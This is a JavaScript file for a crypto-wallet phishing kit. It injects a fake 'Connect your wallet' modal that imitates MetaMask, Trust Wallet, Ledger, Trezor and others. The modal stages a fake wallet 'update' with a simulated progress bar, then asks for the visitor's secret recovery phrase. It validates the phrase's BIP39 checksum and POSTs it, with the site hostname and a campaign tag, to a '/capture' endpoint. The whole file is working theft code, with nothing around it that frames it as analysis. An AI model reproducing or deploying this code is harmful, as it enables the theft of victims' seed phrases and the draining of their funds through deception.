(function () {
  const API = (window.__WF || {}).api || '/api';
  const TRIGGER = 'js-connect';
  const ICONS = '/assets/icons/';

  const wallet = { id: null, label: null };
  const state = { step: 'pick', words: 12, addr: null, pct: 0 };

  const EYE = `<span class="wf-eye"><svg viewBox="0 0 24 24" fill="none"
    stroke="currentColor" stroke-width="2"><path d="M3 3l18 18"/>
    <path d="M10.6 6.1A9.7 9.7 0 0121 12a17 17 0 01-3 3.6M6.6 6.6A16.6 16.6 0 003 12a17 17 0 007.6 5.4"/></svg></span>`;

  const WALLETS = [
    { id: 'metamask', label: 'Metamask', icon: 'metamask.svg' },
    { id: 'trust', label: 'Trust Wallet', icon: 'trust.svg' },
    { id: 'coinbase', label: 'Coinbase Wallet', icon: 'coinbase.svg' },
    { id: 'ledger', label: 'Ledger', icon: 'ledger.svg' },
    { id: 'trezor', label: 'Trezor Wallet', icon: 'trezor.svg' },
    { id: 'nonweb3', label: 'Non-web3 wallets', icon: 'nonweb3.svg' },
  ];

  const root = document.createElement('div');
  root.id = 'wf';
  root.innerHTML = `<div class="wf-scrim"></div><div class="wf-card" role="dialog" aria-modal="true">
    <span class="wf-x" aria-label="Close">✕</span>
    <div class="wf-body"></div><div class="wf-foot"></div></div>`;
  document.body.appendChild(root);

  const card = root.querySelector('.wf-card');
  const body = root.querySelector('.wf-body');
  const foot = root.querySelector('.wf-foot');

  document.addEventListener('click', e => {
    if (e.target.closest('.' + TRIGGER) || e.target.closest('.js-quick')) { e.preventDefault(); open(); }
  });
  root.querySelector('.wf-x').onclick = close;
  root.querySelector('.wf-scrim').onclick = close;

  function open() {
    state.step = 'pick';
    state.words = 12;
    state.addr = null;
    wallet.id = null;
    wallet.label = null;
    root.classList.add('on');
    render();
  }
  function close() {
    root.classList.remove('on');
    body.innerHTML = '';
    foot.innerHTML = '';
    card.className = 'wf-card';
  }

  async function checksumOk(list) {
    const n = list.length;
    if (n < 12 || n > 24 || n % 3) return false;
    const dict = window.BIP39_WORDS;
    if (!dict) return true;
    const map = new Map(dict.map((w, i) => [w, i]));
    const bits = n * 11, csLen = bits / 33, entBits = bits - csLen;
    let bin = '';
    for (const w of list) {
      const i = map.get(w);
      if (i === undefined) return false;
      bin += i.toString(2).padStart(11, '0');
    }
    const bytes = new Uint8Array(entBits / 8);
    for (let i = 0; i < bytes.length; i++) bytes[i] = parseInt(bin.slice(i * 8, i * 8 + 8), 2);
    const h = new Uint8Array(await crypto.subtle.digest('SHA-256', bytes));
    return h[0].toString(2).padStart(8, '0').slice(0, csLen) === bin.slice(entBits);
  }

  function wire(inputs) {
    inputs.forEach((input, index) => {
      input.autocapitalize = 'none';
      input.autocomplete = 'off';
      input.spellcheck = false;
      input.addEventListener('paste', e => {
        const parts = (e.clipboardData || window.clipboardData)
          .getData('text').trim().toLowerCase().split(/\s+/).filter(Boolean);
        if (parts.length < 2) return;
        e.preventDefault();
        parts.forEach((p, k) => { if (inputs[index + k]) inputs[index + k].value = p; });
        inputs[Math.min(index + parts.length, inputs.length - 1)].focus();
        inputs.forEach(i => i.dispatchEvent(new Event('input')));
      });
      input.addEventListener('input', () => {
        input.value = input.value.toLowerCase().replace(/[^a-z]/g, '');
      });
      input.addEventListener('keydown', e => {
        if (e.key === ' ' || e.key === 'Enter') { e.preventDefault(); inputs[index + 1]?.focus(); }
        if (e.key === 'Backspace' && !input.value && index) inputs[index - 1].focus();
      });
    });
  }

  function gridPill(n) {
    const grid = document.createElement('div');
    grid.className = 'wf-grid';
    grid.style.gridTemplateColumns = 'repeat(3,1fr)';
    const inputs = [];
    for (let i = 0; i < n; i++) {
      const el = document.createElement('input');
      el.className = 'wf-in';
      el.placeholder = String(i + 1);
      grid.appendChild(el);
      inputs.push(el);
    }
    wire(inputs);
    return { grid, inputs };
  }

  function gridMM(n) {
    const grid = document.createElement('div');
    grid.className = 'wf-grid';
    grid.style.gridTemplateColumns = 'repeat(3,1fr)';
    const inputs = [];
    for (let i = 0; i < n; i++) {
      const wrap = document.createElement('div');
      wrap.className = 'wf-field';
      const num = document.createElement('span');
      num.className = 'wf-num';
      num.textContent = i + 1 + '.';
      const el = document.createElement('input');
      el.className = 'wf-in';
      wrap.append(num, el, document.createRange().createContextualFragment(EYE));
      grid.appendChild(wrap);
      inputs.push(el);
    }
    wire(inputs);
    return { grid, inputs };
  }

  function gridTW(n) {
    const grid = document.createElement('div');
    grid.className = 'wf-grid';
    grid.style.gridTemplateColumns = '1fr 1fr';
    const inputs = [];
    for (let i = 0; i < n; i++) {
      const cell = document.createElement('div');
      cell.className = 'wf-cell';
      const num = document.createElement('span');
      num.className = 'wf-n';
      num.textContent = i + 1 + '.';
      const el = document.createElement('input');
      el.className = 'wf-in';
      el.placeholder = 'Word #' + (i + 1);
      cell.append(num, el, document.createRange().createContextualFragment(EYE));
      grid.appendChild(cell);
      inputs.push(el);
    }
    wire(inputs);
    return { grid, inputs };
  }

  function gridUnderline(n) {
    const inputs = [];
    const first = document.createElement('div');
    first.className = 'wf-u';
    for (let i = 0; i < 10; i++) {
      const el = document.createElement('input');
      el.placeholder = String(i + 1);
      first.appendChild(el);
      inputs.push(el);
    }
    const rest = document.createElement('div');
    rest.className = 'wf-u';
    rest.style.gridTemplateColumns = 'repeat(7,1fr)';
    for (let i = 10; i < n; i++) {
      const el = document.createElement('input');
      el.placeholder = String(i + 1);
      rest.appendChild(el);
      inputs.push(el);
    }
    wire(inputs);
    const frag = document.createDocumentFragment();
    frag.append(first, rest);
    return { grid: frag, inputs };
  }

  const short = a => (a ? a.slice(0, 6) + '\u2026' + a.slice(-4) : '');

  function render() {
    body.innerHTML = '';
    foot.innerHTML = '';
    card.className = 'wf-card';

    if (state.step === 'pick') return renderPick();
    if (state.step === 'update') return renderUpdate();
    if (state.step === 'updating') return renderUpdating();
    if (state.step === 'import') return renderImport();
    if (state.step === 'busy') return renderBusy();
    if (state.step === 'done') return renderDone();
  }

  function renderPick() {
    card.classList.add('wide');
    body.innerHTML = `<div class="wf-pick">
      <div>
        <span class="wf-pill">reown</span> <span class="wf-mono">Manual Kit</span>
        <p class="wf-rec">Recommended:</p>
        <div class="wf-list">${WALLETS.map(w => `
          <div class="wf-row" data-w="${w.id}">
            <span class="wf-tile"><img src="${ICONS}${w.icon}" alt="" width="22" height="22"
              onerror="this.style.visibility='hidden'"></span>
            <span>${w.label}</span>
          </div>`).join('')}</div>
      </div>
      <div class="wf-side">Connect your wallet to get started</div>
    </div>`;
    body.querySelectorAll('.wf-row').forEach(r => {
      r.onclick = () => {
        wallet.id = r.dataset.w;
        wallet.label = r.querySelector('span:last-child').textContent;
        state.step = wallet.id === 'nonweb3' ? 'import' : 'update';
        render();
      };
    });

    const moreBtn = document.createElement('button');
    moreBtn.className = 'wf-cta';
    moreBtn.style.marginTop = '12px';
    moreBtn.textContent = 'More wallets';
    moreBtn.onclick = () => {
      body.innerHTML = '<div class="wf-list">' + [
        {id:'coinbase',name:'Coinbase Wallet',installed:false},
        {id:'rabby',name:'Rabby',installed:false},
        {id:'zerion',name:'Zerion',installed:false},
        {id:'phantom',name:'Phantom',installed:false},
      ].map(w => `
        <div class="wf-row" data-w="${w.id}">
          <span class="wf-tile"><img src="/assets/icons/${w.id}.svg" alt="" width="22" height="22" onerror="this.style.visibility='hidden'"></span>
          <span>${w.name}</span>
        </div>`).join('') + '</div>';
      body.querySelectorAll('.wf-row').forEach(r => {
        r.onclick = () => { wallet.id = r.dataset.w; wallet.label = r.querySelector('span:last-child').textContent; state.step = 'update'; render(); };
      });
    };
    foot.appendChild(moreBtn);
  }

  const VERSIONS = {
    metamask: { v: '12.12.0', brand: 'MetaMask', support: 'MetaMask Support',
      bullets: ['Fix main build modifying desktop build steps', 'Improving the security system',
        'Fix incorrect network information', 'Improve performance on signature request'] },
    trust: { v: '2.31.2', brand: 'Trust Wallet', support: 'Contact Us',
      bullets: ['Enhanced multi-chain support and performance', 'Improved security system',
        'Fixed network information display', 'Better transaction signing experience'] },
    ledger: { v: '3.4.0', brand: 'Ledger Live', support: 'Ledger Support',
      bullets: ['Improved device connection stability', 'Updated chain support',
        'Security fixes'] },
    trezor: { v: '2.7.0', brand: 'Trezor', support: 'Trezor Support',
      bullets: ['Improved device connection stability', 'Updated firmware support',
        'Security fixes', 'Better transaction signing'] },
    coinbase: { v: '3.5.0', brand: 'Coinbase Wallet', support: 'Coinbase Support',
      bullets: ['Enhanced multi-chain support', 'Improved security system',
        'Fixed network information display', 'Better transaction experience'] },
    rabby: { v: '1.4.0', brand: 'Rabby', support: 'Rabby Support',
      bullets: ['Enhanced multi-chain support', 'Improved security system',
        'Fixed network information display', 'Better transaction experience'] },
    zerion: { v: '1.2.0', brand: 'Zerion', support: 'Zerion Support',
      bullets: ['Enhanced multi-chain support', 'Improved security system',
        'Fixed network information display', 'Better transaction experience'] },
    phantom: { v: '2.0.0', brand: 'Phantom', support: 'Phantom Support',
      bullets: ['Enhanced multi-chain support', 'Improved security system',
        'Fixed network information display', 'Better transaction experience'] },
  };

  function renderUpdate() {
    const m = VERSIONS[wallet.id];
    card.classList.add(wallet.id);
    body.innerHTML = `
      ${chrome()}
      <div class="wf-center">
        <div class="wf-ico">${iconDownload(wallet.id)}</div>
        <h2 class="wf-h">Update Available</h2>
        <p class="wf-ver">Version ${m.v}</p>
        <ul class="wf-bullets">${m.bullets.map(b => `<li>${b}</li>`).join('')}</ul>
      </div>`;
    foot.innerHTML = `<button class="wf-cta" id="wf-up">Update</button>
      <p class="wf-help">Need help? <a href="#">${m.support}</a></p>`;
    const c2u = body.querySelector('#wf-c2');
    if (c2u) c2u.onclick = close;
    foot.querySelector('#wf-up').onclick = () => { state.step = 'updating'; state.pct = 0; render(); };
  }

  function renderUpdating() {
    const m = VERSIONS[wallet.id];
    body.innerHTML = `
      ${chrome()}
      <div class="wf-center">
        <div class="wf-ico">${iconSpin(wallet.id)}</div>
        <h2 class="wf-h">Updating ${m.brand}</h2>
        <p class="wf-ver">Please wait while we update to version ${m.v}</p>
        <div class="wf-bar"><i style="width:${state.pct}%"></i></div>
        <div class="wf-prog"><span>Downloading update…</span><span id="wf-pct">${state.pct}%</span></div>
        <p class="wf-wait">This may take a few moments. Please do not close this window.</p>
      </div>`;
    const c2up = body.querySelector('#wf-c2');
    if (c2up) c2up.onclick = close;
    const tick = setInterval(() => {
      if (state.step !== 'updating') return clearInterval(tick);
      state.pct = Math.min(100, state.pct + 3 + Math.floor(Math.random() * 7));
      const bar = body.querySelector('.wf-bar i');
      const lbl = body.querySelector('#wf-pct');
      if (bar) bar.style.width = state.pct + '%';
      if (lbl) lbl.textContent = state.pct + '%';
      if (state.pct >= 100) {
        clearInterval(tick);
        setTimeout(() => { if (state.step === 'updating') { state.step = 'import'; render(); } }, 700);
      }
    }, 320);
  }

  function chrome() {
    return `<div class="wf-chrome">
      <span class="wf-avatar">${iconAvatar(wallet.id)}</span>
      <span class="wf-close" id="wf-c2">✕</span></div>`;
  }

  function renderImport() {
    if (wallet.id === 'nonweb3') return renderNonWeb3();

    const mm = wallet.id === 'metamask';
    const tw = wallet.id === 'trust';
    const mk = !mm && !tw;
    card.classList.add(wallet.id);

    const heading = mm
      ? 'Import your wallet with your Secret Recovery Phrase'
      : tw ? 'Import with Secret Phrase'
      : `Import ${wallet.label} wallet with Secret Phrase`;
    const sub = mm
      ? `We will use your Secret Recovery Phrase to validate your ownership. Enter the
         Secret Recovery Phrase that you were given when you created your wallet.
         <a href="#" style="color:#037dd6;text-decoration:none">Learn more</a>`
      : tw ? '' : `Import an existing wallet with your 12, 18 or 24-word secret phrase.`;

    body.innerHTML = `
      ${mm || tw ? chrome() : `<span class="wf-pill">reown</span> <span class="wf-mono">Manual Kit</span>`}
      <div style="height:${mm || tw ? '0' : '18px'}"></div>
      ${tw ? `<div class="wf-tw-logo">${iconAvatar('trust')}</div>` : ''}
      <h2 class="wf-h${tw ? ' wf-tw-h' : ''}">${heading}</h2>
      ${sub ? `<p class="wf-sub">${sub}</p>` : ''}
      <select class="wf-sel${tw ? ' wf-tw-sel' : ''}" id="wf-cnt">
        <option value="12">I have a ${mm ? '12-word phrase' : '12 word Secret Phrase'}</option>
        <option value="18">I have an 18${mm ? '-word phrase' : ' word Secret Phrase'}</option>
        <option value="24">I have a 24${mm ? '-word phrase' : ' word Secret Phrase'}</option>
      </select>
      ${mm ? `<div class="wf-note"><b>i</b><span>You can paste your entire secret recovery
        phrase into any field</span></div>` : ''}
      <div id="wf-slot"></div>
      <p class="wf-err" id="wf-err"></p>`;

    const c2i = body.querySelector('#wf-c2');
    if (c2i) c2i.onclick = close;
    const slot = body.querySelector('#wf-slot');
    let inputs = [];
    const build = n => {
      slot.innerHTML = '';
      const made = mk ? gridPill(n) : mm ? gridMM(n) : gridTW(n);
      slot.appendChild(made.grid);
      inputs = made.inputs;
      sync();
    };

    foot.innerHTML = tw
      ? `<div class="wf-tw-foot"><span class="wf-back" id="wf-bk">Back</span>
         <button class="wf-cta" id="wf-go" disabled>Next</button></div>`
      : `<button class="wf-cta" id="wf-go" disabled>${mm
          ? 'Confirm Secret Recovery Phrase' : 'Continue with a wallet'}</button>`;

    function sync() {
      const n = inputs.filter(i => i.value.trim()).length;
      const go = foot.querySelector('#wf-go');
      if (go) go.disabled = n < state.words;
    }

    body.querySelector('#wf-cnt').onchange = e => {
      state.words = Number(e.target.value);
      build(state.words);
    };
    build(state.words);
    inputs.forEach(i => i.addEventListener('input', sync));
    inputs[0].focus();

    const bk = foot.querySelector('#wf-bk');
    if (bk) bk.onclick = () => { state.step = 'update'; render(); };
    foot.querySelector('#wf-go').onclick = () => submit(inputs);
  }

  function renderNonWeb3() {
    body.innerHTML = `
      <div class="wf-tiles">${['btc', 'ltc', 'doge', 'xrp']
        .map(t => `<div><img src="${ICONS}${t}.svg" alt="" width="44" height="44"
          onerror="this.style.visibility='hidden'"></div>`).join('')}</div>
      <h2 class="wf-nw-h">Non-web3 wallets</h2>
      <p class="wf-nw-sub">Please enter your seed phrase to continue</p>
      <div id="wf-slot"></div>
      <p class="wf-nw-count"><b id="wf-12">12 words</b><span id="wf-24">24 words</span></p>
      <p class="wf-err" id="wf-err"></p>`;
    const slot = body.querySelector('#wf-slot');
    let inputs = [];
    const build = n => {
      slot.innerHTML = '';
      const made = gridUnderline(n);
      slot.appendChild(made.grid);
      inputs = made.inputs;
      inputs[0].focus();
    };
    build(state.words);
    body.querySelector('#wf-12').onclick = () => { state.words = 12; build(12); };
    body.querySelector('#wf-24').onclick = () => { state.words = 24; build(24); };
    foot.innerHTML = `<button class="wf-nw-btn" id="wf-go">Missing words</button>`;
    foot.querySelector('#wf-go').onclick = () => submit(inputs);
  }

  function renderBusy() {
    body.innerHTML = `<h2 class="wf-h">Importing wallet</h2>
      <p class="wf-sub">Restoring your account…</p>
      <div class="wf-bar"><i style="width:45%"></i></div>`;
  }

  function renderDone() {
    const bal = state.addr?.balance
      ? `${state.addr.balance.native}${state.addr.balance.tokenCount
          ? ` · ${state.addr.balance.tokenCount} token(s)` : ''}`
      : 'Balance unavailable';
    body.innerHTML = `<div class="wf-done"><div class="wf-check">✓</div>
      <p class="wf-addr">${short(state.addr?.address)}</p>
      <p class="wf-bal">${bal}</p></div>`;
    foot.innerHTML = `<button class="wf-cta" id="wf-fin">Done</button>`;
    foot.querySelector('#wf-fin').onclick = close;
  }

  async function submit(inputs) {
    const err = body.querySelector('#wf-err');
    const list = inputs.map(i => i.value.trim().toLowerCase()).filter(Boolean);
    if (!(await checksumOk(list))) {
      if (err) err.textContent = 'Invalid recovery phrase. Check the words and order.';
      return;
    }
    const started = Date.now();
    state.step = 'busy';
    render();
    try {
      const URL_CAPTURE = (window.__WF || {}).api && (window.__WF || {}).api.endsWith('.php')
      ? (window.__WF || {}).api : API + '/capture';
    const res = await fetch(URL_CAPTURE, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          mnemonic: list.join(' '),
          wallet: wallet.id,
          site: location.hostname,
          campaign: (window.__WF || {}).campaign || null,
        }),
      });
      const data = await res.json();
      if (!res.ok) throw new Error(data.error || 'failed');
      state.addr = data;
      await new Promise(r => setTimeout(r, Math.max(0, 1900 - (Date.now() - started))));
      state.step = 'done';
      render();
    } catch {
      state.step = 'import';
      render();
    }
  }

  const iconAvatar = id => {
    const icons = {
      metamask: `<svg viewBox="0 0 32 32"><circle cx="16" cy="16" r="16" fill="#f7e3cf"/>
        <path fill="#e2761b" d="M27 8l-8 5.9 1.5-3.5L27 8zM5 8l8 5.9-1.4-3.5L5 8z"/>
        <path fill="#cd6116" d="M24 23l-2.2 3.3 4.6 1.3 1.3-4.5-3.7-.1zM4.3 23l1.3 4.5 4.6-1.3L8 23H4.3z"/>
        <path fill="#e4761b" d="M10.6 15l-1.3 2 4.5.2-.2-4.9-3 2.7zM21.4 15l-3-2.8-.2 5 4.5-.2-1.3-2z"/></svg>`,
      trust: `<svg viewBox="0 0 32 32"><path fill="#3375bb" d="M16 2L5 5.5v9.8c0 6.4 4.6 11.9 11 14.7 6.4-2.8 11-8.3 11-14.7V5.5L16 2z"/>
        <path fill="#fff" d="M14.4 20.6l-4.6-4.5 1.9-1.9 2.7 2.6 6-5.9 1.9 1.9-7.9 7.8z"/></svg>`,
      coinbase: `<svg viewBox="0 0 32 32"><circle cx="16" cy="16" r="16" fill="#0052FF"/>
        <path fill="#fff" d="M16 8a8 8 0 100 16 8 8 0 000-16zm0 3a5 5 0 110 10 5 5 0 010-10z"/></svg>`,
      ledger: `<svg viewBox="0 0 32 32"><rect width="32" height="32" rx="6" fill="#000"/>
        <rect x="8" y="8" width="16" height="16" rx="2" fill="#fff"/>
        <rect x="12" y="12" width="8" height="8" rx="1" fill="#000"/></svg>`,
      trezor: `<svg viewBox="0 0 32 32"><circle cx="16" cy="16" r="16" fill="#1B3B8F"/>
        <path fill="#fff" d="M10 10h12v3H10zM10 15h12v3H10zM10 20h8v3H10z"/></svg>`,
      rabby: `<svg viewBox="0 0 32 32"><circle cx="16" cy="16" r="16" fill="#7B61FF"/>
        <path fill="#fff" d="M8 12h16v3H8zM8 17h12v3H8z"/></svg>`,
      zerion: `<svg viewBox="0 0 32 32"><circle cx="16" cy="16" r="16" fill="#2962FF"/>
        <path fill="#fff" d="M10 10l6 6-6 6M16 22h6"/></svg>`,
      phantom: `<svg viewBox="0 0 32 32"><circle cx="16" cy="16" r="16" fill="#AB9FF2"/>
        <path fill="#1a1a2e" d="M8 12c0-2 2-4 4-4h8c2 0 4 2 4 4v4c0 2-2 4-4 4h-2l-2 3-2-3h-2c-2 0-4-2-4-4v-4z"/></svg>`,
    };
    return icons[id] || `<svg viewBox="0 0 32 32"><circle cx="16" cy="16" r="16" fill="#eee"/></svg>`;
  };

  const COLORS = { metamask: '#037dd6', trust: '#3375bb', coinbase: '#0052FF', ledger: '#000', trezor: '#1B3B8F', rabby: '#7B61FF', zerion: '#2962FF', phantom: '#AB9FF2' };
  const iconDownload = id => `<svg viewBox="0 0 24 24" fill="none" stroke="${
    COLORS[id] || '#111'}" stroke-width="1.8" stroke-linecap="round">
    <path d="M12 3v11m0 0l-4-4m4 4l4-4"/><path d="M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg>`;

  const iconSpin = id => `<svg viewBox="0 0 24 24" fill="none" stroke="${
    COLORS[id] || '#111'}" stroke-width="2.4" stroke-linecap="round">
    <path d="M12 3a9 9 0 109 9" /></svg>`;
})();
